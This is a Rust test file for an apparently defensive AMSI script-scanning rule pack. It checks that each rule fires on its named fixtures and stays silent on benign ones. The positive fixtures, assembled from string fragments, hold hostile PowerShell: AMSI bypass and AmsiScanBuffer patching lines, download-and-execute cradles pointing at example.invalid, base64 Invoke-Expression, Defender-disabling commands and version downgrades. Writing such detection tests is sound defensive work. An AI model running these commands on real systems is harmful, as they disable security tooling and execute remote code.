//! Rule-pack tests: every built-in script rule against its named positive and negative fixtures,
//! plus evaluation/record bounds. Fixtures are assembled at run time from fragments, so no
//! AMSI-bypass string or test marker is stored whole in the source.

use crate::builtin::{BUILTIN_RULE_FILES, builtin_engine};
use crate::record::{MAX_NAME_CHARS, ScanInput, evaluate, host_prefers_utf16};
use crate::script::{MAX_CONTENT_BYTES, MAX_EXCERPT_CHARS, ScriptEngine};

fn marker() -> String {
    ["AV-AMSI-", "TEST-MARKER-", "6D1F0C"].concat()
}

fn fixture(name: &str) -> Option<String> {
    let amsi = "Amsi";
    let lower = "amsi";
    let b64 = "FromBase64String";
    Some(match name {
        "marker-plain" => format!("Write-Output '{}'", marker()),
        "marker-utf16" => format!("$x = \"{}\"\r\n\t$x | Out-Null", marker().to_lowercase()),
        "marker-partial" => format!("Write-Output '{}{}'", "AV-AMSI-TEST-", "MARKER-6D1F"),
        "benign-admin" => concat!(
            "Get-ChildItem C:\\Temp | Where-Object { $_.Length -gt 1MB } | Remove-Item -WhatIf\n",
            "Get-Service | Sort-Object Status | Format-Table -AutoSize\n",
            "$v = $PSVersionTable.PSVersion; Write-Host \"Version $v\"",
        )
        .to_owned(),
        "amsiutils-initfailed" => format!(
            "[Ref].Assembly.GetType('System.Management.Automation.{amsi}Utils').GetField('{lower}InitFailed','NonPublic,Static').SetValue($null,$true)"
        ),
        "amsiutils-context" => format!(
            "$f = [Ref].Assembly.GetType(\"System.Management.Automation.{amsi}Utils\").GetField(\"{lower}Context\", 'NonPublic,Static')"
        ),
        "amsi-docs" => format!(
            "# AMSI lets applications request scans; see {amsi}ScanBuffer in the SDK documentation."
        ),
        "scanbuffer-patch" => format!(
            "$p = [K32]::GetProcAddress([K32]::LoadLibrary('amsi.dll'), '{amsi}ScanBuffer'); [K32]::Virtual{}($p, [uint32]6, 0x40, [ref]$o); [System.Runtime.InteropServices.Marshal]::Copy($b, 0, $p, 6)",
            "Protect"
        ),
        "virtualprotect-only" => {
            "[K32]::VirtualProtect($addr, 4096, 0x04, [ref]$old) # our own buffer".to_owned()
        }
        "cradle-webclient" => format!(
            "IEX (New-Object Net.WebClient).{}('http://example.invalid/a.ps1')",
            "DownloadString"
        ),
        "cradle-iwr-pipe" => {
            "(Invoke-WebRequest -Uri https://example.invalid/s.ps1 -UseBasicParsing).Content | iex"
                .to_owned()
        }
        "download-to-file" => {
            "(New-Object Net.WebClient).DownloadFile('https://example.invalid/setup.msi', \"$env:TEMP\\setup.msi\")"
                .to_owned()
        }
        "base64-iex" => format!(
            "$s = [Text.Encoding]::Unicode.GetString([Convert]::{b64}('VwByAGkAdABlAA==')); Invoke-Expression $s"
        ),
        "base64-scriptblock" => format!(
            "& ([ScriptBlock]::Create([Text.Encoding]::UTF8.GetString([Convert]::{b64}($p))))"
        ),
        "base64-decode-only" => {
            format!("$bytes = [Convert]::{b64}($cert); [IO.File]::WriteAllBytes('c.cer', $bytes)")
        }
        "defender-disable-rtm" => format!("Set-MpPreference -Disable{} $true", "RealtimeMonitoring"),
        "defender-exclusion" => format!("Add-MpPreference -{} 'C:\\Users\\Public'", "ExclusionPath"),
        "defender-get-pref" => {
            "Get-MpPreference | Select-Object DisableRealtimeMonitoring, ExclusionPath".to_owned()
        }
        "downgrade-v2" => "powershell.exe -Version 2 -NoProfile -Command \"Get-Date\"".to_owned(),
        "downgrade-abbrev" => "Start-Process powershell -ArgumentList '-v 2 -nop -c whoami'".to_owned(),
        "version-check" => {
            "if ($PSVersionTable.PSVersion.Major -lt 5) { Write-Warning 'powershell 5.1 or later is required' }"
                .to_owned()
        }
        _ => return None,
    })
}

fn utf16(s: &str) -> Vec<u8> {
    s.encode_utf16().flat_map(u16::to_le_bytes).collect()
}

/// Rule ids that fire on `text`, in every encoding the provider can receive.
fn fired(engine: &ScriptEngine, text: &str) -> Vec<Vec<String>> {
    [
        engine.scan_bytes(text.as_bytes(), false),
        engine.scan_bytes(&utf16(text), true),
        engine.scan_bytes(&utf16(text), false),
    ]
    .into_iter()
    .map(|hits| hits.into_iter().map(|h| h.rule).collect())
    .collect()
}

#[test]
fn builtin_list_matches_directory() {
    let dir = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../rules/amsi");
    let mut on_disk: Vec<String> = std::fs::read_dir(&dir)
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .filter(|n| n.ends_with(".toml"))
        .collect();
    on_disk.sort();
    let embedded: Vec<String> = BUILTIN_RULE_FILES
        .iter()
        .map(|(o, _)| o.trim_start_matches("builtin/").to_owned())
        .collect();
    assert_eq!(on_disk, embedded);
    for (origin, text) in BUILTIN_RULE_FILES {
        let file = dir.join(origin.trim_start_matches("builtin/"));
        assert_eq!(std::fs::read_to_string(file).unwrap(), *text);
    }
}

#[test]
fn builtin_pack_is_valid_and_sequential() {
    let engine = builtin_engine().unwrap();
    let ids: Vec<&str> = engine.rules().iter().map(|r| r.id.as_str()).collect();
    assert_eq!(
        ids,
        [
            "S-0001", "S-0002", "S-0003", "S-0004", "S-0005", "S-0006", "S-0007"
        ]
    );
    for (origin, _) in BUILTIN_RULE_FILES {
        let rule_id = origin.trim_start_matches("builtin/").get(..6).unwrap();
        assert!(ids.contains(&rule_id), "{origin}");
    }
}

#[test]
fn every_rule_matches_its_positives_and_not_its_negatives() {
    let engine = builtin_engine().unwrap();
    for rule in engine.rules() {
        for name in &rule.tests.positive {
            let text = fixture(name).unwrap_or_else(|| panic!("{}: no fixture {name}", rule.id));
            for ids in fired(&engine, &text) {
                assert!(
                    ids.contains(&rule.id),
                    "{} must match {name}: {ids:?}",
                    rule.id
                );
            }
        }
        for name in &rule.tests.negative {
            let text = fixture(name).unwrap_or_else(|| panic!("{}: no fixture {name}", rule.id));
            for ids in fired(&engine, &text) {
                assert!(!ids.contains(&rule.id), "{} must not match {name}", rule.id);
            }
        }
    }
}

#[test]
fn benign_script_fires_nothing() {
    let engine = builtin_engine().unwrap();
    for ids in fired(&engine, &fixture("benign-admin").unwrap()) {
        assert!(ids.is_empty(), "{ids:?}");
    }
}

#[test]
fn evaluate_builds_bounded_record_and_respects_passive_mode() {
    let engine = builtin_engine().unwrap();
    let text = format!(
        "{}\nWrite-Output '{}'\n{}",
        "#".repeat(5000),
        marker(),
        "x".repeat(5000)
    );
    let content = utf16(&text);
    let input = ScanInput {
        app: format!("PowerShell_{}\u{202E}", "C".repeat(1000)),
        content_name: "c:\\t\\a.ps1".to_owned(),
        session: 7,
        size: u64::try_from(content.len()).unwrap(),
        partial: false,
    };
    let passive = evaluate(&engine, &content, &input, "scan", false, 42, 1);
    assert!(!passive.block);
    let rec = passive.record.unwrap();
    assert_eq!(rec.action, "reported");
    assert_eq!(rec.findings.len(), 1);
    assert_eq!(rec.findings[0].rule, "S-0001");
    assert!(rec.findings[0].excerpt.contains(&marker().to_lowercase()));
    assert!(rec.findings[0].excerpt.chars().count() <= MAX_EXCERPT_CHARS);
    assert_eq!(rec.app.chars().count(), MAX_NAME_CHARS);
    assert!(!rec.app.contains('\u{202E}'));
    assert_eq!(rec.sha256.len(), 64);
    assert!(!rec.partial);
    let line = rec.to_line().unwrap();
    assert_eq!(line.matches('\n').count(), 1);
    assert!(line.ends_with('\n'));
    assert!(line.len() < 8 * 1024, "{}", line.len());

    let blocking = evaluate(&engine, &content, &input, "scan", true, 42, 1);
    assert!(blocking.block);
    assert_eq!(blocking.record.unwrap().action, "blocked");

    // Medium severity (S-0007) never blocks.
    let medium = utf16(&fixture("downgrade-v2").unwrap());
    let ev = evaluate(&engine, &medium, &input, "scan", true, 1, 1);
    assert!(!ev.block);
    assert!(ev.record.is_some());

    // Clean content: no record.
    let clean = utf16(&fixture("benign-admin").unwrap());
    assert!(
        evaluate(&engine, &clean, &input, "scan", true, 1, 1)
            .record
            .is_none()
    );
}

#[test]
fn oversized_content_is_partial_and_capped() {
    let engine = builtin_engine().unwrap();
    let mut content = format!("Write-Output '{}' ", marker()).into_bytes();
    content.resize(MAX_CONTENT_BYTES + 10, b'a');
    let rec = evaluate(
        &engine,
        &content,
        &ScanInput::default(),
        "notify",
        false,
        1,
        1,
    )
    .record
    .unwrap();
    assert!(rec.partial);
    assert_eq!(rec.scanned, u64::try_from(MAX_CONTENT_BYTES).unwrap());
}

#[test]
fn utf16_hosts() {
    assert!(host_prefers_utf16(
        "PowerShell_C:\\Windows\\powershell.exe_10.0"
    ));
    assert!(host_prefers_utf16("JScript"));
    assert!(!host_prefers_utf16("DotNet"));
    assert!(!host_prefers_utf16("OFFICE_VBA"));
    assert!(!host_prefers_utf16(""));
}

#[test]
fn clsid_string_matches_constant() {
    let h = format!("{:032X}", crate::CLSID);
    let s = format!(
        "{{{}-{}-{}-{}-{}}}",
        &h[0..8],
        &h[8..12],
        &h[12..16],
        &h[16..20],
        &h[20..32]
    );
    assert_eq!(s, crate::CLSID_STR);
}
